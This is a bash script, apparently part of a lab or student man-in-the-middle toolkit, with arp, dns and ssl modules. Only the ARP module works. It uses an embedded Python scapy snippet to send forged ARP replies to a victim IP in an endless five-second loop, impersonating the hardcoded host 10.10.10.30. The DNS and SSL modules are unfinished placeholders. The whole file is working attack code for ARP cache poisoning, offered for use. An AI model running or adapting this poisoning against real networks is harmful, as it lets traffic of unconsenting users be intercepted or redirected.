#!/usr/bin/env bash

# Message for the usage of the bash file
usage() {
    echo "Usage: $0 (arp|dns|ssl) [OPTIONS]"
    echo ""
    echo "Module specific usage:"
    echo "  $0 arp <victim ip> [--dryrun]"
    echo "  $0 dns [--dryrun]" # Placeholder for now
    echo "  $0 ssl [--dryrun]" # Placeholder for now
    echo ""
    echo "General options:"
    echo "  --help                Display usage information"
    echo "  --dryrun              Enable dry-run mode"
    echo ""
    echo "arp options:"
    echo "  <victim ip>    Required victim to poison"
}

handleHelp() {
    for argument in "$@"; do
        if [ "$argument" = "--help" ]; then
            usage
            exit 0
        fi
    done
}

# Validates the usage of arp/dns/ssl in the first argument
validateModule() {
    local module="${1:-}"

    case "$module" in
        arp|dns|ssl)
            return 0
            ;;
        *)
            echo "Error: Unknown module $module"
            return 1
            ;;
    esac
}

# Validates general flags such as dryrun and help
validateGeneralFlags() {
    while [ "$#" -gt 0 ]; do
        case "$1" in
            --dryrun)
                dryRun=true
                shift
                ;;

            --help)
                usage
                exit 0
                ;;

            *)
                echo "Error: Unknown option $1"
                return 1
                ;;
        esac
    done

    return 0
}

# Validates the usage of parameters according to which module (arp/dns/ssl) is chosen.
validateModuleArguments() {
    local module="$1"
    local value="${2:-}"

    case "$module" in
        arp)
            if [ -z "$value" ] || [[ "$value" == -* ]]; then
                echo "Error: arp requires a victim ip"
                return 1
            fi
            ;;

        dns)
            # TODO: Add dns parameter validation
            ;;

        ssl)
            # TODO: Add ssl parameter validation
            ;;
    esac

    return 0
}

# Checks if needed dependency is installed on device
checkDependency() {
    local dependency="$1"

    if ! command -v "$dependency" >/dev/null 2>&1; then
        echo "Error: $dependency is not installed"
        return 1
    fi

    return 0
}

checkPythonDependency() {
    if ! python3 -c "import sys" >/dev/null 2>&1; then
        echo "Error: sys is not installed for python"
        exit 1
    fi

    if ! python3 -c "import scapy.all" >/dev/null 2>&1; then
        echo "Error: Scapy is not installed for python"
        exit 1
    fi
}

# Creates a python script with scapy to do the ARP poisoning (HOW IS THIS POSSIBLE WITHIN BASH)
poisonThroughScapy() {
    local victimIP="$1"
    local victimMAC="$2"
    local localMAC="$3"
    local targetWebsite="10.10.10.30"

    checkPythonDependency || exit 1

    python3 - "$victimIP" "$victimMAC" "$localMAC" "$targetWebsite" <<'PYTHON'
import scapy.all as scapy
from scapy.all import ARP
import sys

victimIP = sys.argv[1]
victimMAC = sys.argv[2]
localMAC = sys.argv[3]
pretendIP = sys.argv[4]

arpPoisonPacket = scapy.Ether(dst=victimMAC)/ARP(
    op=2,                  # ARP reply ("is-at")
    psrc=pretendIP,     # pretend to be the website
    hwsrc=localMAC,          # ...at MY mac
    pdst=victimIP,     # tell the victim
    hwdst=victimMAC)

scapy.sendp(arpPoisonPacket)
PYTHON
}

# Does ARP Poisoning :D
arpPoison() {
    local victimIP="$1"
    local localMAC=$(cat "/sys/class/net/eth0/address")
    if [ -z "$localMAC" ]; then
        echo "Error: Could not retrieve local MAC address"
        return 1
    fi

    # Check if the given ip is reachable
    if  ! ping -c 1 -W 2 "$victimIP" >/dev/null 2>&1; then
        echo "Error: Address did not respond, maybe the ip is not on the network."
        return 1
    fi

    local victimMAC=$(ip neigh show "$victimIP" | awk '{print $5}')
    if [ -z "$victimMAC" ]; then
        echo "Error: Could not retrieve victim MAC address"
        return 1
    fi
    poisonThroughScapy "$victimIP" "$victimMAC" "$localMAC"
}

main() {
    local module=""
    local value=""
    local dryRun=false

    # Check if help was requested
    handleHelp "$@"

    # Check if any arguments were provided
    if [ "$#" -eq 0 ]; then
        usage
        exit 1
    fi

    # Check if any flag is passed before a module
    if [[ "$1" == -* ]]; then
        echo "Error: Expected a module, received option $1"
        usage
        exit 1
    fi

    # Extract and validate the module
    module="$1"
    validateModule "$module" || exit 1
    shift

    # Extract module specific positional arguments
    case "$module" in
        arp)
            if [ "$#" -gt 0 ] && [[ "$1" != -* ]]; then
                value="$1"
                shift
            fi
            ;;

        dns)
            # TODO: Add dns parameter validation
            ;;

        ssl)
            # TODO: Add ssl parameter validation
            ;;
    esac

    # Validate remaining general flags
    validateGeneralFlags "$@" || exit 1

    validateModuleArguments "$module" "$value" || exit 1

    # Display validated configuration
    echo "Selected module: $module"
    echo "Value: $value"
    echo "Dry run: $dryRun"

    # Module execution will go here
    case "$module" in
    arp)
        if [ "$dryRun" = true ]; then
            echo "[DRY RUN] Would ARP Poison the given IP"
            return 0
        fi

        echo "Executing periodic ARP Poisoning..."
        
        checkDependency ip || exit 1
        checkDependency python3 || exit 1

        while true; do    
            arpPoison "$value"
            sleep 5
        done
        ;;

    dns)
        echo "Executing DNS"

        # TODO: DNS checks and execution
        ;;

    ssl)
        echo "Executing SSL"

        # TODO: SSL checks and execution
        ;;
esac
}

main "$@"